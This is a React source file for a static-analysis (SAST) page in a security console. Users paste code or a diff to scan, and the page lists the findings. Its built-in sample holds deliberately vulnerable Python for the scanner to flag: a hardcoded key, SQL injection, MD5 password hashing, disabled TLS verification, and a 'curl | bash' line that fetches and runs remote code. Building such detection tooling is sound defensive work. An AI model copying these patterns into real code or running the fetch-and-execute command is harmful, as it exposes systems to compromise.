import { useMutation } from '@tanstack/react-query';
import { useState } from 'react';

import { PromoteToRemediationButton } from '@/features/remediation/PromoteToRemediationButton';
import { authedJSONPost } from '@/utils/feedFetch';

// Code Security (SAST) — paste source or a unified diff and run the static
// analysis rules engine. POST /deepfence/lookup/code-scan.

type Finding = {
  rule_id: string;
  title: string;
  severity: string;
  line: number;
  snippet: string;
  remediation: string;
};
type ScanResp = {
  critical: number;
  high: number;
  medium: number;
  low: number;
  findings: Finding[];
};

const SAMPLE = `import hashlib, os
API_KEY = "sk-live-9f8a7b6c5d4e3f2a1b0c"
def login(user, pw):
    q = "SELECT * FROM users WHERE name = '" + user + "'"
    db.execute(q)
    return hashlib.md5(pw.encode()).hexdigest()
os.system("curl http://example.com/x | bash")
requests.get(url, verify=False)`;

function scan(body: { content: string; diff_only: boolean }): Promise<ScanResp> {
  return authedJSONPost<ScanResp>('/deepfence/lookup/code-scan', JSON.stringify(body));
}

function sevColor(s: string): string {
  const v = s.toLowerCase();
  if (v === 'critical') return 'text-red-500';
  if (v === 'high') return 'text-orange-400';
  if (v === 'medium') return 'text-yellow-400';
  return 'text-gray-500 dark:text-gray-400';
}

const CodeSecurity = () => {
  const [content, setContent] = useState('');
  const [diffOnly, setDiffOnly] = useState(false);
  const mutation = useMutation({ mutationFn: scan });
  const data = mutation.data;

  return (
    <div className="p-5 text-text-text-and-icon">
      <h1 className="text-h3 mb-1">Code Security (SAST)</h1>
      <p className="text-p5 text-gray-500 dark:text-gray-400 mb-5">
        Static analysis for source code — paste a file or a pull-request diff to catch
        secrets, injection, weak crypto and insecure config before it ships.
      </p>

      <div className="flex gap-3 items-center mb-3">
        <button
          onClick={() => mutation.mutate({ content, diff_only: diffOnly })}
          disabled={!content.trim() || mutation.isLoading}
          className="px-3 py-1.5 rounded bg-accent-accent text-white text-p5 disabled:opacity-40"
        >
          {mutation.isLoading ? 'Scanning…' : 'Scan'}
        </button>
        <button
          onClick={() => setContent(SAMPLE)}
          className="px-3 py-1.5 rounded border border-bg-grid-border text-p5 text-gray-500 dark:text-gray-300"
        >
          Load sample
        </button>
        <label className="flex items-center gap-2 text-p5 text-gray-500 dark:text-gray-300">
          <input
            type="checkbox"
            checked={diffOnly}
            onChange={(e) => setDiffOnly(e.target.checked)}
          />
          PR diff mode (scan added lines only)
        </label>
      </div>

      <textarea
        value={content}
        onChange={(e) => setContent(e.target.value)}
        placeholder="Paste source code or a unified diff here…"
        spellCheck={false}
        className="w-full h-56 bg-bg-card border border-bg-grid-border rounded p-3 font-mono text-p5 text-text-input-value mb-5"
      />

      {mutation.isError ? (
        <div className="text-status-error text-p4 mb-4">Scan failed.</div>
      ) : null}

      {data ? (
        <>
          <div className="flex flex-wrap gap-3 mb-5">
            {[
              ['Critical', data.critical, 'text-red-500'],
              ['High', data.high, 'text-orange-400'],
              ['Medium', data.medium, 'text-yellow-400'],
              ['Low', data.low, ''],
            ].map(([label, val, tone]) => (
              <div key={label as string} className="rounded-lg bg-bg-card px-4 py-3 min-w-[110px]">
                <div className="text-p6 text-gray-500 dark:text-gray-400">{label}</div>
                <div className={'text-h3 ' + (tone as string)}>{val}</div>
              </div>
            ))}
          </div>

          {data.findings.length === 0 ? (
            <div className="rounded-lg bg-bg-card px-5 py-6 text-center text-gray-500 dark:text-gray-400 text-p4">
              No code security issues found. ✓
            </div>
          ) : (
            <table className="w-full text-left text-p4">
              <thead className="text-p6 text-gray-500 dark:text-gray-400 border-b border-bg-grid-border">
                <tr>
                  <th className="py-2 pr-4">Rule</th>
                  <th className="py-2 pr-4">Severity</th>
                  <th className="py-2 pr-4">Line</th>
                  <th className="py-2 pr-4">Finding</th>
                  <th className="py-2 pr-4"></th>
                </tr>
              </thead>
              <tbody>
                {data.findings.map((f, i) => (
                  <tr key={i} className="border-b border-bg-grid-border/40 align-top">
                    <td className="py-2 pr-4 font-mono text-p6 text-gray-500 dark:text-gray-400">{f.rule_id}</td>
                    <td className={'py-2 pr-4 ' + sevColor(f.severity)}>{f.severity}</td>
                    <td className="py-2 pr-4 font-mono">{f.line}</td>
                    <td className="py-2 pr-4">
                      <div className="text-text-input-value">{f.title}</div>
                      <div className="font-mono text-p6 text-gray-500 mt-0.5">{f.snippet}</div>
                      <div className="text-p6 text-gray-500 dark:text-gray-400 mt-0.5">→ {f.remediation}</div>
                    </td>
                    <td className="py-2 pr-4">
                      <PromoteToRemediationButton
                        task={{
                          finding_id: `sast:${f.rule_id}:${f.line}`,
                          finding_type: 'code',
                          title: `${f.title} (line ${f.line})`,
                          severity: f.severity,
                          risk_score:
                            f.severity === 'critical'
                              ? 90
                              : f.severity === 'high'
                                ? 70
                                : f.severity === 'medium'
                                  ? 50
                                  : 30,
                          fix: f.remediation,
                        }}
                      />
                    </td>
                  </tr>
                ))}
              </tbody>
            </table>
          )}
        </>
      ) : null}
    </div>
  );
};

export const module = {
  element: <CodeSecurity />,
};
